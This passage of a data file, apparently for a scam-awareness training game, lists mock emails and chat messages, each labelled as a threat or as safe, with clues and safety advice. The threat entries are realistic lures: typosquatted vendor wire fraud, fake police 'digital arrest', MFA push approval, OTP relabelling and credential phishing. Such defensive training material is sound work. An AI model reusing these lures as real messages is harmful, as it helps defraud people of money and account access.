        "difficulty": "Hard",
        "personas": ["Working Professional"],
        "type": "Email",
        "title": "Vendor Wire Instructions Updated - Subtle Domain Swap",
        "sender_display": "Accounts Receivable (Apex Logistics)",
        "sender_raw": "billing@apex-loglstics.com",
        "reply_to": "billing@apex-loglstics.com",
        "subject": "RE: Invoice #INV-88219 - Updated Banking Coordinates",
        "content": (
            "Hi Priya,\n\n"
            "Attached are the updated banking coordinates for our pending invoice #INV-88219 due this Friday. "
            "Our treasury department migrated from HSBC to Standard Chartered as part of our corporate reorganization.\n\n"
            "Please ensure payment is routed to our new IFSC/Account details attached: "
            "https://apex-loglstics.com/docs/Banking_Wire_Instructions_2024.pdf\n\n"
            "Warm regards,\nFinance Team, Apex Logistics"
        ),
        "meta": {
            "url": "https://apex-loglstics.com/docs/Banking_Wire_Instructions_2024.pdf",
            "domain": "apex-loglstics.com",
            "security_status": "Typosquatting ('l' instead of 'i' in 'loglstics') • BEC Wire Fraud",
            "highlight": "Subtle character swap: 'loglstics' replaces 'logistics' to intercept corporate wire"
        },
        "is_threat": True,
        "threat_type": "Business Email Compromise (Vendor Wire Fraud)",
        "what_this_means": "A high-stakes vendor wire fraud attack. Notice the domain: 'apex-loglstics.com' replaces the first 'i' in 'logistics' with an 'l'. Attackers use this to trick accounts payable into sending thousands of dollars to a scammer's bank account.",
        "clues_to_spot": [
            "Look closely at the domain: 'apex-loglstics.com' has an 'l' instead of an 'i' in 'logistics'",
            "Last-minute request to change bank accounts right before an invoice payment is due",
            "Classic Business Email Compromise (BEC) wire redirection tactic"
        ],
        "how_to_stay_safe": "NEVER change bank payment details based solely on an email. Always place a voice call to a known, pre-established phone number to confirm changes.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "INB_HARD_07",
        "category": "inbox",
        "difficulty": "Hard",
        "personas": ["Everyday User / Senior"],
        "type": "Email",
        "title": "Government Pension Life Certificate Confirmation (Legitimate)",
        "sender_display": "Centralized Pension Processing Portal",
        "sender_raw": "cpengrams@nic.in",
        "reply_to": "cpengrams@nic.in",
        "subject": "Acknowledgement: Digital Life Certificate Processed Successfully",
        "content": (
            "Dear Shri Mohan Verma,\n\n"
            "Your Digital Life Certificate (Jeevan Pramaan) submitted for PPO Number 2018/P/88219 has been verified "
            "by the pension disbursing agency.\n\n"
            "Your monthly pension credit will continue without disruption. You may check your acknowledgement slip "
            "by logging into the National Informatics Centre portal: https://jeevanpramaan.gov.in/\n\n"
            "Department of Pension & Pensioners' Welfare"
        ),
        "meta": {
            "url": "https://jeevanpramaan.gov.in/",
            "domain": "jeevanpramaan.gov.in",
            "security_status": "National Informatics Centre (NIC) Gateway • SPF: PASS • DKIM: PASS",
            "highlight": "Authentic government acknowledgement on .gov.in domain"
        },
        "is_threat": False,
        "threat_type": "Legitimate Government Confirmation",
        "what_this_means": "An authentic confirmation from the Government of India's Jeevan Pramaan portal. The email comes from the National Informatics Centre (nic.in), passes all cryptographic checks, and asks for no passwords.",
        "clues_to_spot": [
            "Sender comes from official National Informatics Centre gateway (nic.in)",
            "Links to the verified government portal (.gov.in)",
            "Informational confirmation of a process you completed, requesting no money or passwords"
        ],
        "how_to_stay_safe": "Official government notifications from `.nic.in` or `.gov.in` addresses confirming routine filings are legitimate and safe to retain.",
        "recommended_action": "Safe / Trust It"
    },

    # =========================================================================
    # SECTION 2: SUSPICIOUS CHAT DEFENDER (DMS, WHATSAPP, SLACK & SUPPORT) - 21 SCENARIOS
    # =========================================================================

    # --- CHAT: EASY (7 Scenarios: 3 Safe, 4 Threats) ---
    {
        "id": "CHAT_EASY_01",
        "category": "chat",
        "difficulty": "Easy",
        "personas": ["College Student"],
        "type": "Instagram DM",
        "title": "Easy Crypto Ambassador Money Scam",
        "sender_display": "Crypto Wealth Club",
        "sender_raw": "Instagram: @wealth_crypto_kingz",
        "subject": "Instagram DM: Paid Campus Ambassador Offer",
        "content": (
            "Hey! We loved your profile! We are paying students Rs. 5,000 every single day to be campus ambassadors. 🚀\n\n"
            "No work required! Just connect your crypto wallet or Google Pay on our reward portal to receive "
            "your first Rs. 5,000 bonus today: http://free-crypto-rewards.club/claim\n\n"
            "Hurry, only 3 spots left!"
        ),
        "meta": {
            "platform": "Instagram Direct Message",
            "intent": "Crypto Wallet Drainer / Phishing",
            "highlight": "Unsolicited stranger promising free money with zero work"
        },
        "is_threat": True,
        "threat_type": "Obvious Social Media Bait Scam",
        "what_this_means": "An obvious social media scam. Strangers messaging you on Instagram promising free daily money with 'no work' are always trying to drain your digital wallet or steal your credentials.",
        "clues_to_spot": [
            "Unsolicited DM from an unverified stranger promising free money",
            "Classic 'too good to be true' claim: Rs. 5,000 a day for 'no work'",
            "Points to an untrusted '.club' website asking to connect your wallet"
        ],
        "how_to_stay_safe": "Never click links from social media DMs promising free money or high-paying jobs with zero work.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "CHAT_EASY_02",
        "category": "chat",
        "difficulty": "Easy",
        "personas": ["Working Professional"],
        "type": "Slack DM",
        "title": "Teammate Asking for Lunch Menu Link",
        "sender_display": "Rahul Sharma (Frontend Engineer)",
        "sender_raw": "Slack: @rahul.sharma (Verified Colleague)",
        "subject": "Slack DM: Team Lunch Order",
        "content": (
            "Hey Priya! Are you joining the team lunch today? "
            "Someone mentioned we're ordering from the Mexican place down the street. "
            "Do you have the link to their menu? Let me know whenever you have a minute!"
        ),
        "meta": {
            "platform": "Corporate Slack Workspace",
            "intent": "Casual Peer Communication",
            "highlight": "Known colleague asking a completely casual, harmless question"
        },
        "is_threat": False,
        "threat_type": "Legitimate Workplace Communication",
        "what_this_means": "A harmless, casual message from a real coworker asking about lunch. There are no links sent, no urgency, and no requests for system access or credentials.",
        "clues_to_spot": [
            "Sent by a verified coworker in your internal corporate Slack workspace",
            "Casual, relaxed tone with zero urgency or panic",
            "Asks a normal everyday question with no requests for passwords or tokens"
        ],
        "how_to_stay_safe": "Casual chat with verified teammates about everyday office matters is completely normal and safe.",
        "recommended_action": "Safe / Trust It"
    },
    {
        "id": "CHAT_EASY_03",
        "category": "chat",
        "difficulty": "Easy",
        "personas": ["Everyday User / Senior"],
        "type": "WhatsApp Message",
        "title": "KBC Kaun Banega Crorepati Lottery Scam",
        "sender_display": "KBC Head Office Mumbai",
        "sender_raw": "WhatsApp: +92-302-1829102",
        "subject": "WhatsApp Message: 25 Lakhs Lottery Win",
        "content": (
            "Congratulations! Your WhatsApp number won 25 Lakhs in the KBC All-India Lucky Draw! 🎊\n\n"
            "To claim your prize money, contact KBC Manager Rana Pratap on WhatsApp at 9812903120 and pay the government "
            "tax registration fee of Rs. 12,500 via Google Pay immediately. Do not tell your family until money arrives!"
        ),
        "meta": {
            "platform": "WhatsApp Message",
            "intent": "Advance-Fee Lottery Scam",
            "highlight": "Foreign country code (+92) pretending to be Mumbai TV headquarters"
        },
        "is_threat": True,
        "threat_type": "Advance-Fee Lottery Fraud",
        "what_this_means": "An obvious lottery fraud. Fraudsters use fake KBC logos and demand an advance tax fee to release non-existent prize money.",
        "clues_to_spot": [
            "Sent from an international country code (+92) while claiming to be an Indian TV show",
            "Demands you pay an upfront 'fee' of Rs. 12,500 to receive prize money",
            "Instructs you to keep it secret from your family"
        ],
        "how_to_stay_safe": "You cannot win a lottery you never entered. Real organizations never demand advance fees via UPI to release winnings.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "CHAT_EASY_04",
        "category": "chat",
        "difficulty": "Easy",
        "personas": ["College Student"],
        "type": "Discord DM",
        "title": "Steam $50 Gift Card Bot Scam",
        "sender_display": "Steam Giveaways Official",
        "sender_raw": "Discord: SteamBot#9102",
        "subject": "Discord DM: Free $50 Steam Wallet Key",
        "content": (
            "Congratulations! You won a $50 Steam Digital Gift Card giveaway! 🎁\n\n"
            "Claim your code immediately by logging into your Steam account here:\n"
            "👉 http://steam-community-login-freegift.com/claim\n\n"
            "Offer expires in 2 hours."
        ),
        "meta": {
            "platform": "Discord Direct Message",
            "intent": "Steam Credential Harvester",
            "highlight": "Fake Steam login page on unofficial domain to steal gaming accounts"
        },
        "is_threat": True,
        "threat_type": "Gaming Phishing (Account Stealer)",
        "what_this_means": "A widespread Discord scam targeting gamers. An unsolicited bot claims you won a gift card and directs you to a lookalike website to steal your Steam username, password, and inventory.",
        "clues_to_spot": [
            "Unsolicited bot DM about a giveaway you never entered",
            "Fake website address: 'steam-community-login-freegift.com', not 'steamcommunity.com'",
            "Demands you log in with your credentials to 'claim' a prize"
        ],
        "how_to_stay_safe": "Never log into third-party websites with your gaming credentials. Legitimate Steam gift cards are redeemed directly inside the official Steam client.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "CHAT_EASY_05",
        "category": "chat",
        "difficulty": "Easy",
        "personas": ["Working Professional", "Everyday User / Senior"],
        "type": "WhatsApp Message",
        "title": "Broadband Customer Care Resolution Alert",
        "sender_display": "Airtel Care Official",
        "sender_raw": "WhatsApp: Verified Green Badge (Airtel Care)",
        "subject": "WhatsApp Alert: Ticket Closed",
        "content": (
            "Hi Priya, your ticket #INC-88219 regarding home broadband connectivity has been marked resolved. "
            "Our field engineer confirmed that fiber signal levels are back to normal.\n\n"
            "If you still experience issues, reply to this chat or call our 24x7 customer care at 121."
        ),
        "meta": {
            "platform": "WhatsApp Verified Business",
            "intent": "Legitimate Support Ticket Update",
            "highlight": "Official WhatsApp green verified tick with standard 121 helpline"
        },
        "is_threat": False,
        "threat_type": "Legitimate Telecom Notification",
        "what_this_means": "A legitimate customer service resolution message from your internet provider. It comes from an official verified WhatsApp business profile with a green badge and gives standard support phone numbers.",
        "clues_to_spot": [
            "Verified green badge on WhatsApp for an official corporate business",
            "Relates to your real open support ticket (#INC-88219)",
            "No suspicious external links or requests for passwords"
        ],
        "how_to_stay_safe": "Verified business notifications that relate to your real open tickets and provide standard customer care numbers are safe.",
        "recommended_action": "Safe / Trust It"
    },
    {
        "id": "CHAT_EASY_06",
        "category": "chat",
        "difficulty": "Easy",
        "personas": ["Everyday User / Senior"],
        "type": "WhatsApp Message",
        "title": "Apartment Society Maintenance Due Date",
        "sender_display": "RWA Secretary (Palm Grove Apartments)",
        "sender_raw": "WhatsApp: RWA Official Group",
        "subject": "WhatsApp Notice: Monthly Maintenance Due",
        "content": (
            "Dear Residents,\n\n"
            "A gentle reminder that society maintenance charges (Rs. 2,200) for November are due by the 10th. "
            "Please pay via the MyGate app or by direct bank transfer to the society's registered account mentioned on your maintenance slip.\n\n"
            "RWA Committee"
        ),
        "meta": {
            "platform": "Residential Society WhatsApp Group",
            "intent": "Routine Community Billing Notice",
            "highlight": "Directs residents to standard community app or physical slip details"
        },
        "is_threat": False,
        "threat_type": "Legitimate Community Announcement",
        "what_this_means": "A routine, authentic residential maintenance reminder in your apartment society group. It directs residents to the standard MyGate app or bank details already on your physical slip.",
        "clues_to_spot": [
            "Sent in your verified apartment society group by the known committee",
            "Directs to your standard payment app (MyGate) or official physical invoice",
            "No suspicious links or urgent panic threats"
        ],
        "how_to_stay_safe": "Pay society maintenance only through the established community app or official society bank account.",
        "recommended_action": "Safe / Trust It"
    },
    {
        "id": "CHAT_EASY_07",
        "category": "chat",
        "difficulty": "Easy",
        "personas": ["College Student", "Everyday User / Senior"],
        "type": "Telegram DM",
        "title": "YouTube Video Liker Part-Time Job Scam",
        "sender_display": "Global Digital Media HR",
        "sender_raw": "Telegram: @media_earn_jobs",
        "subject": "Telegram DM: Earn Rs. 2,500 daily liking videos",
        "content": (
            "Hello! We have an easy part-time job from home. Just like 3 YouTube videos every day, and we pay Rs. 150 per like! "
            "Send a screenshot of your like to receive payment.\n\n"
            "To unlock VIP tasks with Rs. 5,000 daily payouts, you must first deposit Rs. 1,000 into our company pool!"
        ),
        "meta": {
            "platform": "Telegram Direct Message",
            "intent": "Prepaid Task Scam",
            "highlight": "Demands an upfront deposit to unlock payouts"
        },
        "is_threat": True,
        "threat_type": "Prepaid Task Scam",
        "what_this_means": "A notorious 'task scam'. Fraudsters recruit people on Telegram with simple video-liking tasks, then demand that victims deposit thousands of rupees to unlock bigger payouts, disappearing with the money.",
        "clues_to_spot": [
            "Unsolicited job offer on Telegram offering high pay for trivial tasks like liking videos",
            "Requires you to 'deposit money' to earn money (legitimate employers NEVER make you pay)",
            "Classic prepaid task pyramid scheme"
        ],
        "how_to_stay_safe": "No legitimate job will ever ask you to pay money or deposit funds to receive work.",
        "recommended_action": "Report Threat"
    },

    # --- CHAT: MEDIUM (7 Scenarios: 4 Safe, 3 Threats) ---
    {
        "id": "CHAT_MED_01",
        "category": "chat",
        "difficulty": "Medium",
        "personas": ["Working Professional"],
        "type": "Slack DM",
        "title": "IT Helpdesk Emergency MFA Push Approval",
        "sender_display": "Alex Vance (Corporate Security Desk)",
        "sender_raw": "Slack: @alex.vance (IT Operations)",
        "subject": "Slack DM: Active Breach Investigation",
        "content": (
            "Hi Priya! Sorry to message you directly. Our SOC detected an unauthorized login attempt "
            "on your corporate account from an IP address in Eastern Europe.\n\n"
            "To terminate the attacker's active session, I've pushed an identity verification prompt to your "
            "Microsoft Authenticator app. Could you quickly read me the 2-digit number or hit 'Approve' right now so we can lock them out?"
        ),
        "meta": {
            "platform": "Corporate Slack Workspace",
            "intent": "MFA Fatigue / Push Hijacking",
            "highlight": "Attacker is attempting to log into the user's account and needs the user to approve the MFA push"
        },
        "is_threat": True,
        "threat_type": "MFA Push Fatigue / IT Helpdesk Impersonation",
        "what_this_means": "The attacker already has your password and is trying to bypass your Two-Factor Authentication! They triggered a login push to your phone and are messaging you on Slack pretending to be IT so you hit 'Approve'.",
        "clues_to_spot": [
            "Legitimate IT staff will NEVER ask you to approve an MFA prompt or read out an authentication code",
            "The MFA prompt was triggered by the attacker trying to break into your account",
            "Uses emergency panic ('active breach') to pressure you into acting without thinking"
        ],
        "how_to_stay_safe": "Never approve an MFA prompt you didn't initiate yourself. If someone messages you asking for an MFA approval or code, deny the prompt and notify your real security team immediately.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "CHAT_MED_02",
        "category": "chat",
        "difficulty": "Medium",
        "personas": ["Everyday User / Senior"],
        "type": "WhatsApp Message",
        "title": "Cousin in Medical Emergency from New Number",
        "sender_display": "Unknown (+91-98721-09412)",
        "sender_raw": "WhatsApp: +91-98721-09412 (Profile Pic: Cousin Rohan)",
        "subject": "WhatsApp Chat: Urgent Medical Emergency",
        "content": (
            "Uncle, it's Rohan! I lost my phone while traveling and my wallet was stolen. I am at a clinic near Chandigarh. "
            "I need to pay for an emergency scan immediately but my UPI is blocked on this temporary phone.\n\n"
            "Can you please Google Pay Rs. 15,000 to this clinic receptionist's number: 9872109412? "
            "I will return it tomorrow as soon as I get home. Please don't call Mom, she will panic!"
        ),
        "meta": {
            "platform": "WhatsApp Message",
            "intent": "Family Emergency Impersonation",
            "highlight": "Scammer copied relative's photo from social media and demands secrecy"
        },
        "is_threat": True,
        "threat_type": "Family Emergency Impersonation Scam",
        "what_this_means": "A manipulative family impersonation scam. Scammers download a relative's photo from Facebook or Instagram, message from an unfamiliar number claiming an emergency, and beg for money while insisting you 'don't call Mom'.",
        "clues_to_spot": [
            "Sent from an unfamiliar phone number claiming to be a close relative",
            "Explicitly insists that you must NOT call other family members ('Don't call Mom')",
            "High emotional pressure demanding non-refundable cash transfers"
        ],
        "how_to_stay_safe": "Whenever someone texts claiming to be a relative in trouble from a new number, ALWAYS call their known existing phone number or call another family member directly before sending any money.",
        "recommended_action": "Verify First"
    },
    {
        "id": "CHAT_MED_03",
        "category": "chat",
        "difficulty": "Medium",
        "personas": ["Working Professional"],
        "type": "Slack DM",
        "title": "Coworker Requesting Shared Drive Project Deck",
        "sender_display": "Kavita Rao (Lead Product Designer)",
        "sender_raw": "Slack: @kavita.rao (Verified Team Member)",
        "subject": "Slack DM: Q4 Roadmap Deck Link",
        "content": (
            "Hey Priya! Do you have the link to the Q4 roadmap slides we reviewed in yesterday's sync? "
            "I'm putting together the sprint planning notes in Notion and wanted to link the presentation. "
            "No rush, whenever you're free!"
        ),
        "meta": {
            "platform": "Corporate Slack Workspace",
            "intent": "Legitimate Collaboration",
            "highlight": "Verified coworker asking for an internal document link in the context of ongoing work"
        },
        "is_threat": False,
        "threat_type": "Legitimate Workplace Interaction",
        "what_this_means": "An authentic everyday message from a verified coworker asking for an internal document link. Notice the relaxed tone, lack of urgency, and absence of requests for credentials or downloads.",
        "clues_to_spot": [
            "Verified coworker account within your corporate Slack workspace",
            "Context matches ongoing project collaboration",
            "No requests for passwords, MFA codes, or suspicious external file links"
        ],
        "how_to_stay_safe": "Sharing internal documents with verified colleagues using official corporate cloud permissions (e.g., Google Drive or OneDrive) is safe and normal.",
        "recommended_action": "Safe / Trust It"
    },
    {
        "id": "CHAT_MED_04",
        "category": "chat",
        "difficulty": "Medium",
        "personas": ["Everyday User / Senior"],
        "type": "WhatsApp Message",
        "title": "Digital Arrest Extortion - Fake Police on Video Call",
        "sender_display": "Inspector Rajesh Malhotra (Cyber Crime Branch)",
        "sender_raw": "WhatsApp: +91-88219-01492 (Profile: Police Emblem)",
        "subject": "WhatsApp Call & Chat: Legal Summons / Arrest Warrant",
        "content": (
            "Namaste Shri Verma. I am Inspector Rajesh Malhotra from Cyber Crime Cell, New Delhi.\n\n"
            "During a money laundering raid, a bank account registered under your Aadhaar was seized. "
            "A non-bailable arrest warrant has been prepared. You are currently placed under 'Digital Arrest'.\n\n"
            "To prove your innocence and prevent our flying squad from arresting you, stay on this video call and "
            "install 'AnyDesk' on your phone so our forensic team can verify your bank account."
        ),
        "meta": {
            "platform": "WhatsApp Video Call & Chat",
            "intent": "Digital Arrest Extortion & Remote Access Takeover",
            "highlight": "There is NO legal concept of 'Digital Arrest' in Indian law"
        },
        "is_threat": True,
        "threat_type": "Digital Arrest Extortion (Remote Access Trojan Trap)",
        "what_this_means": "A dangerous extortion scam known as 'Digital Arrest'. Scammers pose as police officers over WhatsApp video calls using fake backdrops and forged arrest warrants, demanding you install AnyDesk so they can empty your bank accounts.",
        "clues_to_spot": [
            "There is NO such thing as 'Digital Arrest' under any law",
            "Police and law enforcement NEVER interrogate citizens or issue warrants over WhatsApp video calls",
            "Demanding you install remote access software like AnyDesk is a dead giveaway of a cyber scam"
        ],
        "how_to_stay_safe": "Hang up immediately! Law enforcement never serves warrants over WhatsApp. Call the National Cyber Crime Helpline at 1930 or visit your local police station.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "CHAT_MED_05",
        "category": "chat",
        "difficulty": "Medium",
        "personas": ["College Student"],
        "type": "WhatsApp Message",
        "title": "Professor Sharing Assignment Extension on Class Group",
        "sender_display": "Prof. S. K. Gupta (Faculty Advisor)",
        "sender_raw": "WhatsApp: Official Class Group",
        "subject": "Class Group Notice: Assignment Deadline Extended",
        "content": (
            "Dear Students, In view of the inter-college tech fest scheduled for tomorrow, the submission deadline "
            "for Lab Assignment 3 is extended to Monday at 05:00 PM. Please upload your code directly to your existing "
            "Google Classroom dashboard as usual.\n\n"
            "Best wishes,\nDepartment of Computer Science"
        ),
        "meta": {
            "platform": "Verified WhatsApp Class Group",
            "intent": "Legitimate Academic Update",
            "highlight": "Known professor message inside official college class group directing to Google Classroom"
        },
        "is_threat": False,
        "threat_type": "Legitimate Academic Announcement",
        "what_this_means": "An authentic classroom update from your real professor. It directs students to their standard Google Classroom portal without any external links or credential requests.",
        "clues_to_spot": [
            "Sent by verified faculty member within established class group",
            "Directs students to existing, standard submission portal (Google Classroom)",
            "No external links, financial demands, or panic language"
        ],
        "how_to_stay_safe": "Academic announcements from known professors in verified college channels directing you to standard platforms are safe.",
        "recommended_action": "Safe / Trust It"
    },
    {
        "id": "CHAT_MED_06",
        "category": "chat",
        "difficulty": "Medium",
        "personas": ["Working Professional"],
        "type": "LinkedIn DM",
        "title": "IEEE Conference Speaker Invitation from Verified Organizer",
        "sender_display": "Dr. Elena Rostova (Program Chair, IEEE Cloud Summit)",
        "sender_raw": "LinkedIn: Verified Profile (500+ Connections, 14 Mutuals)",
        "subject": "LinkedIn Message: Guest Panelist Invitation",
        "content": (
            "Hi Priya, I really enjoyed your recent technical article on zero-trust cloud architecture. "
            "Our program committee would love to invite you as a panelist for the upcoming IEEE Cloud Summit in Bangalore this February.\n\n"
            "You can review the summit themes and committee list on our official conference portal: https://cloudsummit2025.ieee.org\n\n"
            "Let me know if you would be open to a 15-minute briefing call next week!"
        ),
        "meta": {
            "platform": "LinkedIn Direct Message",
            "intent": "Legitimate Professional Networking",
            "highlight": "Verified profile pointing to legitimate ieee.org conference domain"
        },
        "is_threat": False,
        "threat_type": "Legitimate Professional Invitation",
        "what_this_means": "An authentic professional invitation from a verified conference organizer. The link goes directly to the genuine IEEE organization website (.ieee.org).",
        "clues_to_spot": [
            "Sender has an authentic profile with mutual industry connections",
            "Links to the verified domain of a recognized global body (ieee.org)",
            "No requests for personal passwords, fees, or file downloads"
        ],
        "how_to_stay_safe": "Professional conference invitations that link to reputable .org or institutional domains and request an introductory call are safe to explore.",
        "recommended_action": "Safe / Trust It"
    },
    {
        "id": "CHAT_MED_07",
        "category": "chat",
        "difficulty": "Medium",
        "personas": ["Working Professional"],
        "type": "Customer Support Chat",
        "title": "AWS Support Rep Following Up on Open Cloud Ticket",
        "sender_display": "Marcus T. (AWS Cloud Support Engineer)",
        "sender_raw": "AWS Management Console Support Chat",
        "subject": "AWS Support Case #10291048: RDS Multi-AZ Failover",
        "content": (
            "Hello Priya, this is Marcus following up on Support Case #10291048 regarding your RDS Multi-AZ replication latency.\n\n"
            "Our telemetry shows IOPS utilization dropped back to normal levels after your parameter group update. "
            "Could you confirm if your application endpoints are responding within normal thresholds?"
        ),
        "meta": {
            "platform": "Authenticated AWS Console Support Center",
            "intent": "Legitimate Cloud Support Interaction",
            "highlight": "Inside logged-in AWS console session referencing actual open case"
        },
        "is_threat": False,
        "threat_type": "Legitimate Enterprise Support",
        "what_this_means": "A genuine support engineer responding inside your authenticated AWS Management Console. It references your actual open ticket number and asks an engineering question without requesting account secrets.",
        "clues_to_spot": [
            "Located inside the authenticated AWS Support Center web console",
            "Directly addresses your specific technical issue and ticket ID",
            "Does not ask for root passwords, access keys, or secret tokens"
        ],
        "how_to_stay_safe": "Customer support communications inside authenticated enterprise console dashboards are safe and secure.",
        "recommended_action": "Safe / Trust It"
    },

    # --- CHAT: HARD (7 Scenarios: 3 Safe, 4 Threats) ---
    {
        "id": "CHAT_HARD_01",
        "category": "chat",
        "difficulty": "Hard",
        "personas": ["Working Professional"],
        "type": "Customer Support Chat",
        "title": "Telecom Support Asking for 'Cancellation Code' (Actually Password OTP)",
        "sender_display": "Airtel Fiber VIP Support Desk",
        "sender_raw": "Telegram / WhatsApp Support: Airtel Enterprise Desk",
        "subject": "Chat: Expedited Fiber Upgrade Request",
        "content": (
            "Support Agent [11:30 AM]:\n"
            "Hi Priya, I am processing your pending request for the 1 Gbps Gigabit Fiber plan upgrade.\n\n"
            "To cancel your old plan's billing and apply the 50% employee discount voucher, our billing system "
            "just sent a 6-digit 'Order Cancellation Code' to your registered mobile number via SMS.\n\n"
            "Please read me the 6-digit code on your screen so I can apply the discount before the billing batch closes."
        ),
        "meta": {
            "platform": "Instant Messenger Support Desk",
            "intent": "Pretexting OTP Extraction",
            "highlight": "Attacker renamed a password-reset OTP as an 'Order Cancellation Code' to trick the user"
        },
        "is_threat": True,
        "threat_type": "Pretexting OTP Extraction (Relabeled Token Trap)",
        "what_this_means": "A cunning social engineering trick. The attacker triggered a password reset on your account and pretends to be support, calling the resulting OTP an 'Order Cancellation Code' or 'Discount Code' so you share it without realizing it unlocks your account.",
        "clues_to_spot": [
            "The attacker asks you to read out a 6-digit code received via SMS",
            "Relabeling trick: Scammers call OTPs 'cancellation codes' or 'discount tokens'",
            "If you inspect the actual SMS on your phone, it clearly says 'Your password reset OTP'"
        ],
        "how_to_stay_safe": "ALWAYS read the exact words in an SMS containing a code. If the SMS says 'OTP for login' or 'password reset', NEVER give it to anyone on a call or chat.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "CHAT_HARD_02",
        "category": "chat",
        "difficulty": "Hard",
        "personas": ["Working Professional"],
        "type": "Slack DM",
        "title": "Slack Connect Vendor Updating Wire Details (Subtle Invoice Trap)",
        "sender_display": "Robert Keller (Account Executive, CloudScale Solutions)",
        "sender_raw": "Slack Connect Guest: @robert.keller_external",
        "subject": "Slack Direct Message: Updated Remittance Bank Account",
        "content": (
            "Robert Keller [04:00 PM]:\n"
            "Hi Priya, quick update regarding invoice INV-9812 due next Monday. Our finance team recently migrated "
            "our banking operations to Standard Chartered due to an annual audit.\n\n"
            "Please ensure the wire payment is directed to our new account details attached here: "
            "http://cloudscale-billing-portal.net/updated-wire-instructions.pdf\n\n"
            "Thanks for keeping this updated in your accounts payable system!"
        ),
        "meta": {
            "platform": "Slack Connect External Guest",
            "intent": "Vendor Compromise Payment Redirection",
            "highlight": "Attacker compromised vendor Slack or created lookalike guest to divert invoice funds"
        },
        "is_threat": True,
        "threat_type": "Vendor Fraud / Payment Diversion Scam",
        "what_this_means": "A high-risk vendor payment diversion attack. The attacker compromises an external vendor's account or impersonates them on Slack Connect, asking accounts payable to reroute upcoming invoice payments to a fraudulent bank account.",
        "clues_to_spot": [
            "Sudden request to change banking / remittance details right before an invoice is due",
            "Points to an unofficial domain ('cloudscale-billing-portal.net')",
            "Bypasses standard corporate procurement change-of-banking procedures"
        ],
        "how_to_stay_safe": "NEVER change vendor banking details based solely on an email or chat message. Always verify changes by calling a known, verified contact at the vendor using a pre-established phone number.",
        "recommended_action": "Verify First"
    },
    {
        "id": "CHAT_HARD_03",
        "category": "chat",
        "difficulty": "Hard",
        "personas": ["College Student"],
        "type": "WhatsApp Message",
        "title": "University Nodal Officer Requesting Document Verification in Person",
        "sender_display": "Dr. Ananya Roy (Dean of Student Affairs)",
        "sender_raw": "WhatsApp: Verified University Administration Profile",
        "subject": "WhatsApp Message: Scholarship Merit Audit Verification",
        "content": (
            "Dear Rohit,\n\n"
            "During the verification of state scholarship applications, our nodal office noticed that your income certificate "
            "copy is missing the gazetted stamp.\n\n"
            "Please do NOT share documents over WhatsApp. Bring your original certificate to the Student Affairs Office (Room 104, Admin Block) "
            "tomorrow between 10:00 AM and 02:00 PM for physical verification.\n\n"
            "Regards,\nOffice of Dean of Student Affairs"
        ),
        "meta": {
            "platform": "Verified University Administration WhatsApp",
            "intent": "Legitimate Administrative Instruction (In-Person Verification)",
            "highlight": "Explicitly instructs student NOT to share documents over WhatsApp and directs to campus office"
        },
        "is_threat": False,
        "threat_type": "Legitimate Academic In-Person Advisory",
        "what_this_means": "An authentic administrative notice. Notice that the official explicitly warns you NOT to send documents over WhatsApp and instructs you to bring original papers to the physical campus office.",
        "clues_to_spot": [
            "Explicitly instructs you NOT to share sensitive documents or OTPs over chat",
            "Directs you to a real physical office on campus (Admin Block, Room 104) during business hours",
            "Does not include external links or demand digital payments"
        ],
        "how_to_stay_safe": "Institutional messages that direct you to complete verification in person at an official physical office without demanding money or passwords are safe and legitimate.",
        "recommended_action": "Safe / Trust It"
    },
    {
        "id": "CHAT_HARD_04",
        "category": "chat",
        "difficulty": "Hard",
        "personas": ["Working Professional"],
        "type": "LinkedIn DM",
        "title": "Recruiter Sending Malicious Screening Link via Cloud Redirect",
        "sender_display": "Sarah Jenkins (Executive Talent Partner)",
        "sender_raw": "LinkedIn: Profile with 500+ Connections",
        "subject": "LinkedIn Message: VP Engineering ($180k USD Remote)",
        "content": (
            "Hi Priya, our executive search committee was very impressed by your background. We are shortlisting candidates "
            "for a VP of Cloud Architecture role ($180,000 USD / year).\n\n"
            "Before our CEO interview, please complete our technical skills self-assessment and identity background check:\n"
            "👉 https://firebase-redirect.storage.googleapis.com/screening-portal/eval.html?id=9821\n\n"
            "Best,\nSarah Jenkins"
        ),
        "meta": {
            "url": "https://firebase-redirect.storage.googleapis.com/screening-portal/eval.html?id=9821",
            "domain": "googleapis.com (Cloud Storage Redirect)",
            "security_status": "Abusing Trusted Cloud Storage (Google APIs) to Host Credential Harvester",
            "highlight": "Attackers host phishing pages on legitimate cloud storage (googleapis.com) to bypass domain filters"
        },
        "is_threat": True,
        "threat_type": "Cloud Storage Hosted Phishing (Living-Off-The-Land)",
        "what_this_means": "A sophisticated recruitment scam. Attackers host malicious HTML credential harvesters on legitimate cloud storage (storage.googleapis.com) so the link looks trusted and bypasses spam filters.",
        "clues_to_spot": [
            "Recruiter uses free cloud storage hosting (.storage.googleapis.com) instead of a corporate careers portal",
            "Requests sensitive identity documents and credentials before any interview has taken place",
            "Unrealistically high compensation to induce impulsive compliance"
        ],
        "how_to_stay_safe": "Legitimate enterprise recruiting teams host assessments on recognized hiring platforms (Greenhouse, Lever, Workday), never on raw Google Cloud Storage buckets.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "CHAT_HARD_05",
        "category": "chat",
        "difficulty": "Hard",
        "personas": ["Everyday User / Senior"],
        "type": "WhatsApp Message",
        "title": "Bank Branch Manager Inviting to Annual Locker Audit (Legitimate)",
        "sender_display": "State Bank of India (Local Branch)",
        "sender_raw": "WhatsApp: Verified SBI Branch Contact",
        "subject": "Locker Agreement Renewal Notice",
        "content": (
            "Dear Shri Mohan Verma,\n\n"
            "As per the revised RBI locker guidelines, your safe deposit locker agreement at our CP Branch requires "
            "the updated supplementary stamping.\n\n"
            "Please visit our branch with your original KYC documents and locker key during banking hours before the end of next month. "
            "No fee or payment is required for this agreement update.\n\n"
            "Warm regards,\nBranch Manager, SBI Connaught Place"
        ),
        "meta": {
            "platform": "WhatsApp Verified Business Contact",
            "intent": "Legitimate In-Person Banking Advisory",
            "highlight": "Invites customer to physical bank branch with zero links and zero fee demands"
        },
        "is_threat": False,
        "threat_type": "Legitimate In-Person Banking Advisory",
